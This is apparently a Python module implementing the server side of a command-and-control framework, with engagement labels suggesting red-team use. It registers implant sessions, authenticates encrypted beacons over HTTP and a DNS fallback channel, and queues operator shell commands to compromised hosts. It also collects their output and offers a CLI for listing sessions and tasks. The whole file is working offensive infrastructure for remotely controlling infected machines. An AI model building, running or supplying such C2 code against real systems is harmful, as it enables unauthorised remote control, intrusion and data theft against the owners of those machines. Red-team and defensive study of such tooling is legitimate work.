"""C2 server: session registry, encrypted tasking, operator CLI backend."""
from __future__ import annotations

import argparse
import json
import sys
import threading
import time
from typing import Any

from ..db import Store
from ..net.web import HttpServer, Request, Response, Router
from ..util import log, unb64
from .protocol import open_register, open_sealed_versioned, psk_from, seal, seal_v2


class C2:
    def __init__(self, store: Store, psk: bytes, *, engagement: str = "",
                 interval: float = 60.0, host: str = "0.0.0.0", port: int = 8443,
                 certfile: str = "", keyfile: str = "", trust_proxy: bool = False) -> None:
        self.store = store
        self.psk = psk
        self.interval = interval
        self.host = host
        self.port = port
        self.engagement = engagement
        self.engagement_id = 0
        if engagement:
            eng = store.engagement(engagement)
            if not eng:
                raise SystemExit(f"engagement '{engagement}' not registered")
            self.engagement_id = int(eng["id"])
        self.lock = threading.Lock()
        # sid -> (seq, sealed response) for exact retry replay without reprocessing
        self._resp_cache: dict[int, tuple[int, str]] = {}
        self.router = Router()
        self._wire()
        self.server = HttpServer(self.router, host, port,
                                 certfile=certfile or None, keyfile=keyfile or None,
                                 trust_proxy=trust_proxy)

    # ------------------------------------------------------------------ routes
    def _wire(self) -> None:
        @self.router.route("GET", "/health")
        def health(req: Request, p: dict) -> Response:
            return Response.json({"ok": True, "sessions": len(self.store.sessions(self.engagement_id or None))})

        @self.router.route("POST", "/api/v1/register")
        def register(req: Request, p: dict) -> Response:
            try:
                payload = open_register(self.psk, req.json)
            except Exception:
                log().warn("c2", "registration rejected", ip=req.remote_ip)
                return Response.json({"error": "bad frame"}, 403)
            ts = float(payload.get("ts") or 0)
            if not ts or abs(time.time() - ts) > 3600:
                log().warn("c2", "registration rejected (stale frame)", ip=req.remote_ip)
                return Response.json({"error": "stale frame"}, 403)
            key = payload["key"]
            # Idempotent: a beacon retrying after a lost response gets its
            # original session back instead of orphaning a duplicate.
            existing = self.store.session_by_key(key)
            if existing and (not self.engagement_id or int(existing.get("engagement_id") or 0) == self.engagement_id):
                return Response.json({"sid": int(existing["id"]), "interval": self.interval})
            sid = self.store.create_session(
                self.engagement_id, key, host_label=payload.get("hostname") or payload.get("host", ""),
                remote_ip=req.remote_ip, ua=req.ua,
            )
            self.store.event("INFO", "c2", "new session", {"sid": sid, "ip": req.remote_ip,
                                                           "host": payload.get("hostname")},
                             engagement_id=self.engagement_id or None)
            log().info("c2", f"session {sid} registered", host=payload.get("hostname"), ip=req.remote_ip)
            return Response.json({"sid": sid, "interval": self.interval})

        @self.router.route("POST", "/api/v1/beacon")
        def beacon(req: Request, p: dict) -> Response:
            body = req.json
            if not body.get("o"):
                return Response.json({"error": "missing sealed outputs"}, 400)
            try:
                sid, seq = int(body["s"]), int(body["q"])
            except (KeyError, TypeError, ValueError):
                return Response.json({"error": "bad envelope"}, 400)
            status, payload = self._handle_beacon(sid, seq, str(body["o"]), req.remote_ip)
            return Response.json(payload, status)

    # ------------------------------------------------------------------ shared beacon core
    def _handle_beacon(self, sid: int, seq: int, sealed_outputs: str,
                       remote_ip: str = "") -> tuple[int, dict[str, Any]]:
        """Authenticate first, then mutate state exactly once per sequence.

        - missing/undecryptable outputs: error, ZERO mutation (an attacker
          guessing a sid must not be able to poison last_seq or strand tasks)
        - seq == last_seq: exact retry replay of the cached response, no
          reprocessing of outputs, no new dispatch (lost-response safety)
        - seq < last_seq or seq > last_seq+1: rejected
        - task completions are validated as a batch and session-scoped
        HTTP and DNS transports share this handler (and its lock) verbatim.
        """
        session = self.store.session(sid)
        if not session:
            return 404, {"error": "unknown session"}
        try:
            key = unb64(session["key_b64"])
            outputs, frame_ver = open_sealed_versioned(key, sid, seq, sealed_outputs)
        except Exception as exc:
            return 400, {"error": "bad envelope", "detail": str(exc)[:80]}
        last_seq = session.get("last_seq")
        last_seq = int(last_seq) if last_seq is not None else -1
        with self.lock:
            cached = self._resp_cache.get(sid)
            if seq == last_seq and cached is not None and cached[0] == seq:
                return 200, {"d": cached[1]}
            if seq <= last_seq:
                return 409, {"error": "replayed sequence"}
            if seq != last_seq + 1:
                return 409, {"error": "sequence gap"}
            items = outputs.get("outputs", []) if isinstance(outputs, dict) else []
            if not isinstance(items, list):
                return 400, {"error": "outputs must be a list"}
            # Validate the whole batch before mutating anything.
            for item in items:
                if not isinstance(item, dict) or not item.get("task_id"):
                    continue
                task = self.store.task_status(int(item["task_id"]))
                if task is None or int(task["session_id"]) != sid or task["status"] != "dispatched":
                    return 400, {"error": f"task {item.get('task_id')} not awaiting output for this session"}
            for item in items:
                if isinstance(item, dict) and item.get("task_id"):
                    self.store.complete_task_scoped(
                        int(item["task_id"]), sid, str(item.get("output", ""))[:32000])
            tasks = self.store.due_tasks(sid)
            for t in tasks:
                self.store.mark_dispatched(int(t["id"]))
            self.store.touch_session(sid, remote_ip)
            self.store.set_last_seq(sid, seq)
            payload = {
                "tasks": [{"id": t["id"], "cmd": t["cmd"]} for t in tasks],
                "interval": self.interval,
                "ts": time.time(),
            }
            # Reply in the implant's own protocol version (PS implant = v2).
            sealed = seal_v2(key, sid, seq, payload) if frame_ver == 2 else seal(key, sid, seq, payload)
            self._resp_cache[sid] = (seq, sealed)
            return 200, {"d": sealed}

    # ------------------------------------------------------------------ dns bridge
    def handle_dns(self, obj: dict[str, Any], peer) -> dict[str, Any]:
        """Same semantics over TXT records; used by the DNS fallback channel."""
        if not obj.get("o"):
            return {"error": "missing sealed outputs"}
        try:
            sid, seq = int(obj["s"]), int(obj["q"])
        except (KeyError, TypeError, ValueError) as exc:
            return {"error": str(exc)[:80]}
        _status, payload = self._handle_beacon(sid, seq, str(obj["o"]), peer[0] if peer else "")
        return payload

    # ------------------------------------------------------------------ lifecycle
    def serve_forever(self) -> None:
        log().info("c2", f"listening on {self.host}:{self.port}", engagement=self.engagement)
        self.server.serve_forever()

    def start(self):
        return self.server.start()


# --------------------------------------------------------------------------- CLI helpers
def add_task(store: Store, sid: int, cmd: str) -> int:
    if not store.session(sid):
        raise SystemExit(f"unknown session {sid}")
    tid = store.add_task(sid, cmd)
    log().info("c2", f"task {tid} queued for session {sid}", cmd=cmd)
    return tid


def show_sessions(store: Store) -> str:
    rows = store.sessions()
    if not rows:
        return "no sessions"
    lines = [f"{'id':>4}  {'host':<28} {'remote':<16} {'last seen':<22} pending"]
    for s in rows:
        pending = len([t for t in store.tasks(int(s["id"])) if t["status"] != "done"])
        lines.append(f"{s['id']:>4}  {(s['host_label'] or '-')[:28]:<28} "
                     f"{(s['remote_ip'] or '-')[:16]:<16} {s['last_seen'][:19]:<22} {pending}")
    return "\n".join(lines)


def show_tasks(store: Store, sid: int) -> str:
    rows = store.tasks(sid)
    if not rows:
        return "no tasks"
    out = []
    for t in rows:
        out.append(f"--- task {t['id']} [{t['status']}] {t['cmd']}")
        if t["output"]:
            out.append(t["output"].rstrip())
    return "\n".join(out)


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(prog="segf-c2", description="SEF command server")
    p.add_argument("--db", default=None)
    p.add_argument("--engagement", default="")
    p.add_argument("--psk", required=True)
    p.add_argument("--host", default="0.0.0.0")
    p.add_argument("--port", type=int, default=8443)
    p.add_argument("--interval", type=float, default=60)
    p.add_argument("--certfile", default="")
    p.add_argument("--keyfile", default="")
    return p


def main(argv: list[str] | None = None) -> int:
    args = build_parser().parse_args(argv)
    store = Store(args.db)
    c2 = C2(store, psk_from(args.psk), engagement=args.engagement, interval=args.interval,
            host=args.host, port=args.port, certfile=args.certfile, keyfile=args.keyfile)
    try:
        c2.serve_forever()
    except KeyboardInterrupt:
        pass
    return 0


if __name__ == "__main__":
    sys.exit(main())
